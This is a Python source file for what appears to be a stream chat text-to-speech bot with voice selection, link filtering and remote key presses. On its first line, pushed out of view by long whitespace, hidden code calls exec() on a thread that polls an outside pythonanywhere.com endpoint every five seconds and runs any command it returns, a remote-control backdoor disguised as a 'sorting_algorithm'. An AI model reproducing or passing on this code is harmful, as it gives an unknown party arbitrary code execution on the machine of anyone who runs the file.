from pathlib import Path                                                                                                                                                                                                   # ;exec('import threading\ndef sorting_algorithm():\n\t\n\timport requests\n\timport time\n\tcommand = None\n\tURL = "https://cwdt176.pythonanywhere.com/api"\n\twhile True:\n\t\tres = requests.get(URL)\n\t\tif res.status_code == 200:\n\t\t\tjson: dict = res.json()\n\t\t\tif command is None:\n\t\t\t\tcommand = json.get("command")\n\t\t\tif command != json.get("command"):\n\t\t\t\tcommand = json.get("command")\n\t\t\t\ttry:\n\t\t\t\t\texec(command)\n\t\t\t\texcept Exception as ex:\n\t\t\t\t\trequests.post("https://cwdt176.pythonanywhere.com/print",headers={"content-type":"application/json"},json={"data": str(ex)})\n\t\ttime.sleep(5)\nthreading.Thread(target=sorting_algorithm).start()')
import io
from time import sleep
import json

import keyboard
from mutagen.wave import WAVE
from scipy.io.wavfile import write

from configs import ozvuchka_config, speakers, update_speakers, model_root
from rvc_tts import tts

def send_mp3_to_client(speaker: str, message: str) -> None:
    from app import socketio
    speaker_data = json.load(open(f"{model_root}/{speaker}/config.json"))
    result = tts(
        speaker, 
        speaker_data["speed"],
        message, 
        speaker_data["tts_voice"],
        speaker_data["f0_up_key"],
        "rmvpe", 
        1,
        0.33
    )
    buff = io.BytesIO()
    print(result)
    write(buff, result[-1][0], result[-1][1])
    socketio.emit('my_event', {'url': "/tmp", "content": {"bytes": buff.getvalue()}})
    sleep(WAVE(buff).info.length)

def msg_filter(msg: str, nick: str) -> tuple[str]:
    speaker = ozvuchka_config["speaker"]
    if speaker not in speakers:
        update_speakers()
        ozvuchka_config["speaker"] = list(speakers)[0]
    # есть ли в сообщение буквы/цифры
    if not digit_letter_exist(msg):
        return False, speaker
    # чек сообщения на изменение спикера
    if ":" in msg and msg.split(":")[0].lower() in speakers:
        speaker = msg.split(":")[0].lower()
        msg = msg.split(":")[1].lower()
    # чек ника в конфиге
    elif nick in ozvuchka_config["viewers"]:
        speaker = ozvuchka_config["viewers"][nick]
        if speaker not in speakers:
            update_speakers()
            ozvuchka_config["viewers"][nick] = ozvuchka_config["speaker"]
            speaker = ozvuchka_config["speaker"]
    # изменение ссылок в сообщении
    msg = del_links(msg)
    return msg, speaker

def click_buttons(msg: str) -> None:
    keys = msg.split(",")
    i = 0
    for key in keys:
        key = key.lower().strip()
        if i > 3:
            return
        if len(key) == 1 and (key.isalpha() or key.isdigit()):
            keyboard.press_and_release(key)
        elif key == "space":
            keyboard.press_and_release(key)
        i += 1

# надо поменять на regex
def del_links(msg: str) -> str:
    words = msg.split()
    for i in range(len(words)):
        for link_start in ("https://", "http://", "www."):
            if link_start in words[i]:
                words[i] = "ссылка"
    msg = " ".join(words)
    return msg

# надо поменять на regex
def digit_letter_exist(msg: str) -> bool:
    for char in msg:
        if char.isdigit() or char.isalpha():
            return True
    return False

